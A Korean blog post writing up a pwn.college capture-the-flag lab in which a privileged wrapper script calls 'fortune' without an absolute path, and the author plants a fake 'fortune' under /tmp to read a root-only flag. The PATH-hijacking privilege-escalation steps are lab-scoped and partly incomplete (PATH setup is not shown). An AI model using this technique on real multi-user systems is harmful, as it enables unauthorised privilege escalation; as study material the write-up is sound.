---
title: "[Shell Script Security] Environment Attacks"
published: 2026-12-15
description: 재밌는 환경 변수 공격
category: STUDY
tags: [Shell]
lang: ko
draft: false
---

# 질문
현대의 OS들은 대부분 `setuid`로 스크립트가 실행되지 못하게 한다.  
그럼에도, 여러 사용자들이 있는 설정으로 구성된 서버에서 
한 유저가 또 다른 유저의 로그인 스크립트나 기타 건드리지 못하는 파일을 건드리게 될 수 있게 되는 현상은 아예 없을까?

[애플 쉘 스크립트 시놉시스 링크](https://developer.apple.com/library/archive/documentation/OpenSource/Conceptual/ShellScripting/ShellScriptSecurity/ShellScriptSecurity.html#//apple_ref/doc/uid/TP40004268-CH8-SW2)

그 질문을 주제로 잡아 어떻게 가능한지 알아보자  

# 환경

환경은 아래와 같다고 생각하고,

```bash
ubuntu@first~the-transient-path:~$ ls -al /challenge/
total 16
drwxr-xr-x 1 root root 4096 Apr 22  2026 .
drwxr-xr-x 1 root root 4096 Dec 15 05:36 ..
-rwxr-xr-x 1 root root   41 Apr 22  2026 .init
-rwsr-xr-x 1 root root   65 Apr 22  2026 run
ubuntu@first~the-transient-path:~$ id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev)
ubuntu@first~the-transient-path:~$ whoami
ubuntu
ubuntu@first~the-transient-path:~$ cat /challenge/.init 
#!/bin/sh
cp /usr/games/fortune /usr/bin
ubuntu@first~the-transient-path:~$ cat /challenge/
.init  run    
ubuntu@first~the-transient-path:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real --environ=all -- /bin/sh -p

fortune
ubuntu@first~the-transient-path:~$ ls -al /flag
-r-------- 1 root root 60 Dec 15 05:36 /flag
```

준비된 건 총 다섯 개의 파일(`fortune`, `run`, `.init`, `/flag`, `exec-suid`) 이다.  
루트가 되어 읽기만 하면 풀리는 문제, 간단하다.  

# 어떻게?
우선 이용 가능한 바이너리는 없다. 딱히 다른 취약점은 모른다.  
사실 알아보지 않은 쪽에 가깝다. 주제가 환경 변수 악용이라, ㅋㅋ  

앞서 첨부한 링크에 들어가면 **Environment Attacks** 라는 중제목을 볼 수 있다.  
환경 변수랑 관련된 부분으로 의심되어 이 내용을 보고 바로 적용해봤다.  

계획을 세울 필요도 없이, 명쾌히 내려진 결론은:  
**루트 권한으로 돌아가는** 프로세스에 탑승하여 파일을 열고 읽기  

우선 파일 내용들을 다시 한 번 살펴보자.

# 파일 분석

## `.init`

```bash
# /challenge/.init

#!/bin/sh
cp /usr/games/fortune /usr/bin
```

`/usr/games/fortune` 바이너리를 `/usr/bin`으로 옮긴다.  

## `run`
```bash
# /challenge/run

#!/usr/bin/exec-suid --real --environ=all -- /bin/sh -p

fortune
```

첫 번째 줄에서 `exec-suid`를 실행시킨다. 그러나, 
<a href="https://ibb.co/F4n6sFDn"><img src="https://i.ibb.co/xq3hmN73/Screenshot-2026-12-15-at-3-05-45-PM.png" alt="Screenshot-2026-12-15-at-3-05-45-PM" border="0"></a>
사진을 보면 알 수 있듯 공식적인 리눅스 바이너리가 아닌 **pwn.college** 에서 만든 것임을 알 수 있다.  
그렇다. 이 문제는 그곳에서 가져왔다... 어쩔 ㅉ.  

`pwnable.college` 환경이 일반적인 리눅스와 약간 달라서(이런 저런 이유로)  
`suid` 대신 그것을 쓴다고 한다. 호오...

그냥 대충 넘어갈 거라고 생각했지? 어림없다. 당신도 같이 이 내용을 보셔야겠습니다.  
짧은 러스트 코드라, 이해하기도 어렵지 않다고 본다.  

```rust
// main.rs의 157-172번 라인
fn parse_options(args: &[String]) -> Result<getopts::Matches, getopts::Fail> {
    let mut parser = Options::new();
    parser.optflag("", "real", "Set real user and group IDs");
    parser.optmulti("", "env", "Set an environment variable", "KEY=VALUE");
    parser.optflag(
        "",
        "no-interpreter-separator",
        "Do not add a script separator",
    );
    parser.optflag(
        "",
        "preserve-script-path",
        "Pass the original trusted script path",
    );
    parser.parse(args)
}
```

`/challenge/run`에서 사용한 플래그는 `real`과 `environ`이다.  
어라, 그런데 이게 무슨 일일까. 대체 `environ` 플래그가 어딨는 거지.  
눈을 씻고(안 씻음) 찾아봐도 보이지 않아. 사실 코드가 짧아서 찾을 필요도 없긴 하고, 어쩌고 저쩌고..  

이건 깃허브 레포다. 당장 커밋 이력을 조사하면 된다.  
그럼 커밋 `62a82aa` 에서 다음 부분(32번째 줄)을 발견하게 된다:  
```rust
...
    opts.optopt("", "environ", "Environment policy: safe (default), none, or all", "MODE");
...
```
그래그래, 프로세스에 남아있는 환경 변수를 모두 전달하는 거다, 그런 얘기구만.  
또 `main`의 윗부분에서 스크립트 파일을 읽고 인자를 `shebang`(**193번째 줄**)에서 가져오는 걸 확인 가능하다.  
즉 간단히 말해 해당 파일이 가진 권한으로 쉘 열어 `fortune`을 실행시킨다.  
이렇게 정리가 된다.  

그럼 `fortune`이 뭔 놈인지 알아보자.  

## `fortune`

```bash
ubuntu@first~the-transient-path:~$ fortune
Courage is resistance to fear, mastery of fear--not absence of fear.  Except a
creature be part coward it is not a compliment to say it is brave; it is merely
a loose misapplication of the word.  Consider the flea!--incomparably the
bravest of all the creatures of God, if ignorance of fear were courage.
Whether you are ...
                -- Mark Twain, "Pudd'nhead Wilson's Calendar"
ubuntu@first~the-transient-path:~$ fortune
There is no character, howsoever good and fine, but it can be destroyed by
ridicule, howsoever poor and witless.  Observe the ass, for instance: his
character is about perfect, ...
                -- Mark Twain, "Pudd'nhead Wilson's Calendar"
ubuntu@first~the-transient-path:~$ fortune
You will have good luck and overcome many hardships.
ubuntu@first~the-transient-path:~$ echo "wTF"
wTF
```

...그냥 아무 격언 보여주는 듯 하다... 궁금하면 이미 설치된 gdb로 열어서 분석할 수 있다.  
난 상당히 기대하고 봤다가 별 게 없어서 적지 않겠다..

취약한 게 무엇인지, 이제 보이지 않는가?  

# 익스플ㄹㄹㄹㄹㄹㄹㄹㄹㄹ로잇!!!!!!!!!!
바로 `fortune` 이라고 절대경로를 넣지 않는 점에서, 일어나고 마는 것이다, 그런 얘기예요.  
처음 바이너리를 찾기 시작할 위치를 우리는 `/tmp/67`에 두었다.  

```bash
# /tmp/67/fortune
#!/bin/sh
cat flag
```
아래처럼 작성하고
```bash
ubuntu@first~the-transient-path:~$ chmod +x /tmp/67/fortune 
ubuntu@first~the-transient-path:~$ /challenge/run 
pwn.college{redacted}
ubuntu@first~the-transient-path:~$ 
```
실행 권한을 부여한 뒤 `challenge/run`을 통해 실행하면 플래그를 얻게 된다.  
꽤 재밌지 않은가?

비슷한 내용은 추후 작성하고 이 글에 레퍼런스/같이 보면 좋은 글 느낌으로 연결하겠다.  
+) 참고로 바이러스는 아직도 개발 중이지만, 글 쓸 여력이 되지 않는,,,
